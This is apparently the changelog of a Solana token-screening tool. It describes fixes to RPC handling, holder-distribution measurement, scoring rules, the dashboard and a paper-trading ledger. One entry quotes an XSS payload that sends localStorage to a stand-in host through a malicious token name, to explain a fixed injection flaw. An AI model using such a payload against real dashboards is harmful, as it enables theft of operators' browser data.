# Changelog

## 0.2.0 — second self-review: the on-chain layer was lying (2026-12-04)

Everything below was measured against live Solana mainnet and live free-tier RPC
endpoints, from two different networks (a VPS and a GitHub runner) so that "it works
on my box" could not be the explanation. Reproduce with
`docs/probe_holders.py` and `.github/workflows/rpc-probe.yml`.

### 1. The headline on-chain metric never fired (critical)

`holder_concentration()` used `getTokenLargestAccounts`. That method is walled off on
**every** free public endpoint:

| endpoint | answer |
|---|---|
| api.mainnet-beta.solana.com | `429 Too many requests for a specific RPC call` (6 tries over 15s, never once succeeded) |
| solana-rpc.publicnode.com | `403 -32602 Indexed requests require a personal token` |
| solana.publicnode.com | `429 -32005 Rate limit exceeded` |
| solana.drpc.org | `400 chain is not available on free plan` |
| rpc.ankr.com/solana | `403 API key is not allowed to access blockchain` |

So on a stock install **every token** got `-8 holder distribution unavailable` and the
`-30 / -15` concentration penalty — the whole reason to look at holder data — never
executed. The README called this "best effort"; it was in fact dead.

Holders are now read with `getProgramAccounts` + a `memcmp` filter on the mint and a
40-byte slice: one call, the **whole** distribution, not just the top 20. Measured on
three real tokens from the trending feed:

| mint | token program | accounts | top-10 | time | body |
|---|---|---|---|---|---|
| `9D45a…pump` | token-2022 | 11,908 | 22.59% | 0.20s | 2.8 MB |
| `CM65K…pump` | spl-token | 14,456 | 26.15% | 0.23s | 3.4 MB |
| `8TiMk…XaQ` | token-2022 | 38,815 | 22.33% | 0.66s | 9.3 MB |

Sanity check: the summed account balances matched the mint's `supply` to within
0.002%, which is how we know the table is complete rather than truncated.

### 2. The liquidity pool was being scored as a whale (high, false positives)

`top-10 = sum of the 10 biggest token accounts` counts the **pool's own vault**. Measured
on QEPE (`9D45a…pump`): its #2 token account, holding **2.76%** of supply, has as its
authority exactly the GeckoTerminal pool address `HcnmUwDt…iqjN` — the QEPE/SOL pool.

Effect on live rows, before → after (same scan, same token):

| token | top-10 by account | top-10 by owner | vault share excluded |
|---|---|---|---|
| WLFI | 97.9% → `-30 AVOID` | **4.2%** | 93.7% |
| Wsclock | — | 3.77% | 88.85% |
| QRL | — | 16.28% | 83.10% |

Each token's top accounts are now resolved to their authority, grouped (splitting supply
across accounts is the standard way to dodge a top-10 check) and the pool vault is
removed. Both numbers are kept in the payload: `top10_pct` (accounts, comparable to the
old number) and `top10_pct_by_owner` (the honest one, used for scoring).

### 3. A JSON-RPC error was reported as a network failure (high)

`chain.call()` treated every 4xx as transient: six attempts, exponential backoff, then
`"all RPC endpoints failed"` — while the response body plainly said
`chain is not available on free plan`. Two of the three default endpoints were in that
state for **every method**, so each call paid two dead round-trips plus 1.5–3.6s of
sleeps before reaching the one endpoint that worked.

Now the client classifies per response:

- `429` / `-32005` → rate limited: retry the same endpoint with backoff, remember it.
- `400/403` + "personal token" / "paid plan" / "access forbidden" → **unsupported for
  this method on this endpoint**: remembered for an hour, never retried.
- anything else (`-32602 Invalid params`, bad filter…) → raise immediately with the
  real message. Our own bugs must not look like the node's fault.

A regression test caught a real-world wording trap: publicnode says `require a personal
token`, not `requires` — the marker list was too specific to match it.

### 4. One token could return 95 MB (high, OOM risk)

`getProgramAccounts` on a large-cap returned **95 MB, 80 MB and 63 MB** bodies (measured
on the trending feed; those tokens have hundreds of thousands of accounts). On the 1 GB
VPS this project runs on, that is a swap death or an OOM kill. Bodies are now streamed
with a 24 MB cap — `Content-Length` is checked before reading — and an oversized table
degrades to `holder table too large to sample` instead of eating RAM. 24 MB covers
everything in the long tail (the three tokens above are 2.8–9.3 MB).

### 5. Free-tier quota is small: holder reads are now budgeted (medium)

14 tokens scanned back-to-back measured **3 of 14** holder tables: after a burst, the one
endpoint that serves `getProgramAccounts` throttles and the rest fail. Each scan now
spends a budget (`--holder-budget`, default 6, most liquid first), results are cached per
mint for 30 minutes, and unmeasured rows say `deferred — holder-table quota, next scan
picks it up` instead of looking like a real reading. Steady state fills the whole table.

### 6. A failed RPC call made a token look *safer* (high)

`mint_info()` failing left `mint_authority = None`, and `None` means "authority revoked".
An unreachable node therefore produced a **higher** score than a verified token. Authority
is now `"unknown"` when the mint could not be read, which costs `-8` and says so:
`-8 mint authority unknown (RPC could not confirm)`. Unknown is never silently revoked.

### 7. Blockers were reported as `IGNORE` (medium)

`Policy.decide()` checked the score band before the hard rules, so a token with a live
mint authority and a low score was labelled `IGNORE` — hiding the reason it must never be
traded. Blockers are now evaluated first: `BLOCKED — mint authority live`.

### 8. A 0% transfer fee was flagged as a honeypot (medium)

`transfer_fee = bool(extension_state)` — a dict is always truthy, so a mint carrying the
extension with 0 basis points and no authority left was blocked. The fee is now read
properly: active only when `newerTransferFee.basisPoints > 0` **or** a
`transferFeeConfigAuthority` can still raise it.

### 9. Duplicate pools: the first one in the feed won (medium)

A token trades in up to five pools. Dedupe happened before sorting, so a $9k pool listed
first hid the token's $900k pool — and then the ranking sorted by that wrong number.

### 10. Every row reported "+0 healthy liquidity" first (medium)

Reasons were appended in rule order and the dashboard shows the first one, so the operator
read `+0 healthy liquidity` while the actual problem sat at the bottom of the list.
Reasons are now ordered by cost: biggest penalty first.

### 11. Enrichment failure showed a score of 0 (medium)

A failed lookup returned a row with no verdict; the UI rendered `0` and `?` — a data
failure disguised as "the most dangerous token on the board". Such rows are now
`UNKNOWN` / `SKIPPED` with the error attached.

### 12. Dashboard: token symbols were injected as HTML (high)

Symbols, bands and rationales were interpolated into `innerHTML`. Token names come from a
public API, so anyone can deploy a Solana token called
`<img src=x onerror=fetch('//x/'+localStorage.x)>` and land it in the operator's dashboard.
The UI now builds every node with `textContent`; a test asserts the file contains no
`innerHTML` / `insertAdjacentHTML` / `outerHTML` at all.

### 13. Everyone could trigger scans (medium)

`POST /api/refresh` was unauthenticated and every stale `GET` started a scan, so a public
deployment was a free scan cannon pointed at the RPC quota. Refreshes are now rate limited
to one per 15s (429 with `retry_after_s`) and require a bearer token when `DASHBOARD_TOKEN`
is set.

### 14. The paper ledger could never realise a P&L (medium)

There was no way to close a position, so `realised_usd` was permanently `0.00` and
`pnl` re-priced mints that were already closed. Added `close_position()` and
`pnl --close <mint> --close-price <px>`; `pnl` now marks only genuinely open positions.
A position with no quote is reported as `priced: false, pnl: null` instead of flat, and a
half-written line no longer takes the whole journal down.

### 15. Smaller fixes

- `notify`: Telegram Markdown is escaped (a `_` in a symbol made the API answer 400 and
  the alert vanished silently), `None%` is gone, and only actionable rows are alerted.
- `chain.largest_accounts()` returned the raw token amount under a key called `pct`
  (100% wrong by six orders of magnitude). Removed with the rest of that code path.
- `inspect` resolves the deepest pool for the mint, so the vault exclusion works there too.
- `serve` flushes its banner, gained `--host/--pages/--limit/--holder-budget`.
- Deleted leftover `_dbg.py` / `_dbg2.py`.

### Tests

16 → 37, still no network required (`tests/test_rpc_layer.py` covers the endpoint
classification, the vault exclusion, owner grouping and the size cap with fake
responses).

### Still not fixed, on purpose

- **A bonding-curve PDA is still counted as a holder.** On a fresh pump.fun token the
  curve legitimately holds most of the supply; that is real sell pressure, so removing it
  would understate risk. It is reported as `pool_vault_pct` when the authority matches the
  pool address, and shown in the drawer.
- **The deep-dive (`inspect`) and the scan share one RPC budget.** A paid endpoint
  (`SOLANA_RPC=helius/quicknode`) removes the budget and the 24 MB cap is the only limit.

---

## 0.1.1 — self-review fixes (2026-12-04)

Three real bugs found by auditing the code against what the README claims.

### 1. Exit probe was sized wrong (critical — invalidated the headline feature)

`Jupiter.depth()` sized the sell as `size_usd / SOL_PRICE * 1e9` **base units of the token under
test**. For a $0.00193 token with 6 decimals that is ~$0.97 — a 100x undersized probe, so thin
tokens showed almost no price impact and scored as safe.

Measured before/after on `9D45a…pump` (QEPE):

| probe | amount | notional | price impact |
|---|---|---|---|
| old | 500,000,000 base units | $0.97 | 0.82% |
| fixed | 51,813,471,502 base units | $100.00 | 1.01% |

On a genuinely thin pool the same bug reported `0.0%` on a route where the real $100 exit costs
`23.7%`. Fixed by `exit_probe_amount(size_usd, price_usd, decimals)`; `depth()` now refuses to
guess (returns `ok: False`) when price/decimals are unknown.

### 2. Unmeasurable exit could still be a `PAPER_BUY`

Tokens with **no route at all** scored 65/100 (unknown liquidity −12, holders unknown −8, pool <1h
−15) and the policy bought them. "I cannot quote this" must never be a buy signal: the policy now
hard-stops with `BLOCKED — exit depth not measurable`, and unknown/zero liquidity costs −45.

### 3. Paper ledger duplicated positions on every run

`record_decisions()` appended a new `PAPER_BUY` each time the agent re-scanned the same token, so
running `tailhound paper` three times opened a 3x position. The ledger now tracks open mints and
skips duplicates.

### Smaller fixes

- `hunt()` truncated to `limit` **before** sorting by liquidity, so `--limit 1` returned whatever
  the feed listed first instead of the most liquid candidate. Sort now happens first.
- `GET /api/candidates` ran the scan synchronously and could hang the request for ~30s; it now
  triggers the background scan thread and returns the cached result immediately.
- `scan --notify-dry-run` was `store_true, default=True` — a flag that could never be false. Replaced
  with `--notify-live` (dry-run stays the default).

Tests: 11 → 16 (`tests/test_jupiter.py`, `tests/test_regressions.py`). All green.